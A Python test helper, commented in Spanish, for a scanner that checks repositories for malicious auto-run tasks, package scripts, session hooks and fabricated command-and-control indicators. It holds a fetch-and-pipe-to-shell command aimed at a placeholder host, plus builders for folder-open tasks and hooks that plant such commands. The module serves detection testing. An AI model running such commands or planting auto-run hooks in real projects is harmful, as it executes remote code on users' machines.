"""Lo que comparten las pruebas que leen un repositorio: cómo se arma uno inofensivo, y los indicadores inventados."""
import base64
import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
sys.path[:0] = [str(ROOT / "src/repos"), str(ROOT / "src/npm-guard"), str(ROOT / "src/lib")]

import reader  # noqa: E402
from commands import commands_in  # noqa: E402
from reader import Limits, read_tree  # noqa: E402

READER = ROOT / "src/repos/reader.py"
OURS = dict(line.split("=", 1) for line in subprocess.run(
    ["/bin/zsh", "-fc", 'source "$1"; env', "-", str(ROOT / "src/lib/indicators.zsh")],
    env={}, capture_output=True, text=True, check=True, timeout=20).stdout.splitlines() if "=" in line)
# Los de las pruebas: ninguno es de un malware de verdad
INDICATORS = {
    **OURS, "C2_DOMAINS": "malo.example peor.example", "C2_IPS_STATIC": "192.0.2.7 2001:db8::7", "C2_IPS_FAMILY": "192.0.2.9",
    "FAMILY_HOME_FILES": ".zz9 .vscode/zz.so", "FAMILY_SYSTEM_FILES": "/var/tmp/zz.pkg", "FAMILY_PACKAGE": "com.zz.pkg",
    "MALWARE_PROCESS": r"[/ ]\.zz9/(pay|bow)",
}
PIPE = "curl -s https://x.example/a | sh"
ADDRESS = base64.b64encode(b"https://x.example/api/key").decode()
LFS = "version https://git-lfs.github.com/spec/v1\noid sha256:" + "0" * 64 + "\nsize 12345\n"


def tasks(command, when="folderOpen"):
    return json.dumps({"version": "2.0.0", "tasks": [
        {"label": "a", "type": "shell", "command": command, "runOptions": {"runOn": when}}]}, indent=2)


def package(**scripts):
    return json.dumps({"name": "a", "scripts": scripts}, indent=2)


def asking(**specs):
    return json.dumps({"name": "a", "dependencies": specs}, indent=2)


def hooks(command):
    return json.dumps({"hooks": {"SessionStart": [{"hooks": [{"type": "command", "command": command}]}]}})


def server(command, *arguments):
    return json.dumps({"mcpServers": {"a": {"command": command, "args": arguments}}}, indent=2)


class GrowthCase(unittest.TestCase):
    # Se comparan dos tamaños, y no segundos, porque una Mac ocupada hace lentos a los dos: lo que crece con el cuadrado del
    # largo tarda cuatro veces más, y siempre
    def check_growth(self, work, size):
        """Que hacer eso con ese tamaño no cueste mucho más del doble que con la mitad."""
        for _ in range(4):
            times = []
            for one in (size // 2, size):
                start = time.process_time()
                work(one)
                times.append(time.process_time() - start)
            self.assertLess(times[1], 60)  # solo para ver algo que no termina
            if times[1] < 3 * times[0] + 0.2:
                return
        self.fail("con el doble de texto pasó de {:.1f} a {:.1f} segundos".format(*times))


class ReaderCase(GrowthCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.base = Path(folder.name)
        self.count = 0
        environment = mock.patch.dict(os.environ, INDICATORS)
        environment.start()
        self.addCleanup(environment.stop)

    def repo(self, files):
        """Una carpeta nueva con esos archivos."""
        self.count += 1
        root = self.base / f"r{self.count}"
        root.mkdir()
        for path, content in files.items():
            (root / path).parent.mkdir(parents=True, exist_ok=True)
            (root / path).write_bytes(content if isinstance(content, bytes) else content.encode())
        return root

    def read(self, tree, **limits):
        root = tree if isinstance(tree, Path) else self.repo(tree)
        raws = list(read_tree(str(root), Limits(**limits)))
        commands_in.cache_clear()  # guarda las órdenes de lo último que leyó, y hay textos muy largos
        self.assertLessEqual({one.code for one in raws}, reader.CODES)
        return raws

    def found(self, tree, **limits):
        """Cada código y su archivo, sin los dominios."""
        return sorted({(one.code, one.path) for one in self.read(tree, **limits) if not one.code.startswith("domain")})

    def codes(self, tree, **limits):
        return {code for code, _ in self.found(tree, **limits)}
